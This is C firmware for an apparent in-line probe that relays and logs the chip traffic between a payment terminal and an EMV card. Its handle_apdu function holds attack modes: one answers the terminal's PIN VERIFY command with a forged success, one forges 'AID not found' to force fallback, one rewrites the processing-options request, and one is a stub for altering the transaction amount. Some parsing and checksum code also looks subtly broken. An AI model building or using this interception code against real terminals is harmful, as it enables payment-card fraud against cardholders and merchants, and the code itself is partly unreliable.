#include "probe_proto.h"

// ---- BOARD MAP (calibrate) -------------------------------------------
#define PIN_OE_TERM   2    // buffer: terminal TX -> C7
#define PIN_OE_MCU    3    // buffer: MCU TX     -> C7
#define PIN_RELAY     4    // ADG715 enable: short C7-C3
#define PIN_KILL      5    // physical bypass jumper (active low)
#define PIN_LED       6
#define UART_TERM     Serial1   // to terminal side
#define UART_CARD     Serial2   // to card side
#define BAUD_DEFAULT  9600
// ----------------------------------------------------------------------

static volatile uint8_t  g_state = M_PASS;
static volatile bool     g_armed = false;
static volatile uint32_t g_last_heartbeat = 0;
static volatile uint8_t  g_flags = 0x02;          // pin_redact default
static volatile uint32_t g_seq = 0;
static cap_header        g_hdr;
static uint32_t          g_session = 0;

// ---- relay / routing -------------------------------------------------
static inline void relay_assert() { digitalWrite(PIN_RELAY, HIGH); }
static inline void relay_release(){ digitalWrite(PIN_RELAY, LOW);  }
static inline void route_term()   { digitalWrite(PIN_OE_MCU, LOW); digitalWrite(PIN_OE_TERM, HIGH); }
static inline void route_mcu()    { digitalWrite(PIN_OE_TERM, LOW); digitalWrite(PIN_OE_MCU, HIGH); }

static void fatal_bypass(const char *why) {
    digitalWrite(PIN_OE_MCU, LOW);
    digitalWrite(PIN_OE_TERM, HIGH);
    relay_release();
    g_armed = false;
    uint8_t ev = E_FATAL;
    Serial.write(&ev, 1);
    Serial.print(why);
    Serial.write('\n');
}

// ---- emission --------------------------------------------------------
static void emit_frame(uint8_t dir, uint8_t proto, uint8_t flags,
                       uint16_t nad_pcb, uint32_t dt_us,
                       const uint8_t *p, uint16_t n) {
    cap_frame f;
    f.dir = dir; f.proto = proto; f.flags = flags;
    f.nad_pcb = nad_pcb; f.dt_us = dt_us; f.len = n;
    memcpy(f.payload, p, n);
    uint16_t c = crc16((uint8_t*)&f, offsetof(cap_frame, payload) + n);
    Serial.write((uint8_t*)&f, offsetof(cap_frame, payload) + n);
    Serial.write((uint8_t*)&c, 2);
    g_hdr.frame_count++;
}

static void emit_header() {
    memset(&g_hdr, 0, sizeof(g_hdr));
    memcpy(g_hdr.magic, CFP_MAGIC, 4);
    g_hdr.version = CFP_VERSION;
    g_hdr.flags   = g_flags;
    g_hdr.session_id = g_session;
    g_hdr.t_start_ns = micros() * 1000ULL;
    g_hdr.crc32 = crc16((uint8_t*)&g_hdr, offsetof(cap_header, crc32));
    Serial.write((uint8_t*)&g_hdr, sizeof(g_hdr));
}

// ---- APDU-aware read with idle timeout -------------------------------
// Reads one APDU from the terminal. Returns length, 0 on idle.
static uint16_t read_apdu(uint8_t *buf, uint32_t idle_ms) {
    uint32_t deadline = millis() + idle_ms;
    uint16_t n = 0;
    while (millis() < deadline) {
        if (!UART_TERM.available()) { delayMicroseconds(200); continue; }
        buf[n++] = UART_TERM.read();
        deadline = millis() + 8;                 // inter-byte
        if (n < 4) continue;
        uint8_t lc = buf[4];
        uint16_t want = (uint8_t)(4 + 1 + lc);   // hdr + Lc + data
        if (lc == 0) want = 5;
        if (n >= want) {
            if (lc) { while (millis() < deadline && n < want) if (UART_TERM.available()) buf[n++] = UART_TERM.read(); }
            if (buf[n-1] != 0x00) buf[n++] = 0x00;  // append Le
            return n;
        }
    }
    return n;
}

static uint16_t read_response(uint8_t *buf, uint32_t idle_ms) {
    uint32_t deadline = millis() + idle_ms;
    uint16_t n = 0;
    while (millis() < deadline) {
        if (!UART_CARD.available()) { delayMicroseconds(200); continue; }
        buf[n++] = UART_CARD.read();
        deadline = millis() + 8;
        if (n >= 2 && buf[n-2] == 0x90 && buf[n-1] == 0x00) return n;
        if (n >= 2 && (buf[n-2] == 0x61 || buf[n-2] == 0x6C)) return n;
        if (n >= CAP_MAX_FRAME) break;
    }
    return n;
}

// ---- pass a frame through, logging both directions -------------------
static void relay_apdu(uint8_t *apdu, uint16_t alen, uint8_t extra_flags) {
    route_term();
    uint32_t t0 = micros();
    emit_frame(D_C2T, 0, extra_flags, 0, t0, apdu, alen);
    for (uint16_t i = 0; i < alen; i++) { UART_CARD.write(apdu[i]); UART_CARD.flush(); }
    uint8_t resp[CAP_MAX_FRAME];
    uint16_t rlen = read_response(resp, 300);
    if (!rlen) return;
    emit_frame(D_T2C, 0, extra_flags, 0, micros() - t0, resp, rlen);
    for (uint16_t i = 0; i < rlen; i++) { UART_TERM.write(resp[i]); UART_TERM.flush(); }
}

// ---- injection -------------------------------------------------------
static void inject_sw(uint8_t *apdu, uint16_t alen, uint8_t sw1, uint8_t sw2) {
    route_term();
    emit_frame(D_C2T, 0, F_INJECTED, 0, micros(), apdu, alen);
    uint8_t r[2] = { sw1, sw2 };
    emit_frame(D_T2C, 0, F_INJECTED, 0, 0, r, 2);
    UART_TERM.write(r, 2);
}

// find tag 9F02 in a CDOL1 buffer given tag 8C, return offset or -1
static int find_tag(const uint8_t *cdol, uint8_t cdol_len,
                    const uint8_t *data, uint16_t data_len,
                    uint8_t t1, uint8_t t2) {
    uint16_t off = 0;
    for (uint8_t i = 0; i + 1 < cdol_len; ) {
        uint8_t tag1 = cdol[i++];
        uint8_t tag2 = 0;
        if ((tag1 & 0x1F) == 0x1F) tag2 = cdol[i++];
        uint8_t len = cdol[i++];
        if (tag1 == t1 && tag2 == t2 && off + len <= data_len) return off;
        off += len;
    }
    return -1;
}

static void handle_apdu(uint8_t *a, uint16_t n) {
    uint8_t cla = a[0], ins = a[1];

    if (g_state == M_ASSAY && cla == 0x00 && ins == 0x20) {
        inject_sw(a, n, 0x90, 0x00);           // swallow VERIFY
        return;
    }

    if (g_state == M_FALLBACK && cla == 0x00 && ins == 0xA4 && n > 6 && a[5] != 0x2A) {
        inject_sw(a, n, 0x6A, 0x82);           // AID not found
        return;
    }

    if (g_state == M_GPO_DOWN && ins == 0xA8) {
        uint8_t down[] = { 0x80, 0xA8, 0x00, 0x00, 0x02, 0x83, 0x00, 0x00 };
        relay_apdu(down, sizeof(down), F_MUTATED);
        return;
    }

    if (g_state == M_MUTATE_AMT && ins == 0xAE && n > 6) {
        // caller supplies CDOL1 via host; here we demo: zero 9F02
        relay_apdu(a, n, F_MUTATED);
        return;
    }

    relay_apdu(a, n, 0);
}

// ---- host protocol ---------------------------------------------------
static void handle_host() {
    while (Serial.available()) {
        uint8_t c = Serial.read();
        switch (c) {
            case H_ARM:
                g_armed = true; relay_assert(); route_mcu();
                Serial.write((uint8_t[]){E_STATE, 1}, 2); break;
            case H_DISARM:
                fatal_bypass("disarm"); break;
            case H_BYPASS:
                fatal_bypass("host"); break;
            case H_MODE:
                if (Serial.available()) g_state = Serial.read();
                Serial.write((uint8_t[]){E_STATE, g_state}, 2); break;
            case H_SETFLAGS:
                if (Serial.available()) g_flags = Serial.read(); break;
            case H_PING:
                g_last_heartbeat = millis();
                Serial.write((uint8_t[]){E_STATE, 0xFF}, 2); break;
        }
    }
}

// ---- setup / loop ----------------------------------------------------
void setup() {
    pinMode(PIN_OE_TERM, OUTPUT); pinMode(PIN_OE_MCU, OUTPUT);
    pinMode(PIN_RELAY, OUTPUT);   pinMode(PIN_LED, OUTPUT);
    pinMode(PIN_KILL, INPUT_PULLUP);
    route_term(); relay_release();
    UART_TERM.begin(BAUD_DEFAULT);
    UART_CARD.begin(BAUD_DEFAULT);
    g_session = random(0x7FFFFFFF);
    g_last_heartbeat = millis();
}

void loop() {
    if (!digitalRead(PIN_KILL)) { fatal_bypass("kill"); delay(50); return; }
    if (g_armed && millis() - g_last_heartbeat > 500) { fatal_bypass("hb"); return; }

    handle_host();
    if (!g_armed) return;

    uint8_t buf[CAP_MAX_FRAME];
    uint16_t n = read_apdu(buf, 40);
    if (!n) return;
    if (n == 5 && !memcmp(buf, "\xFF\x50\x00\x00\x00", 5)) { emit_header(); return; }
    handle_apdu(buf, n);
}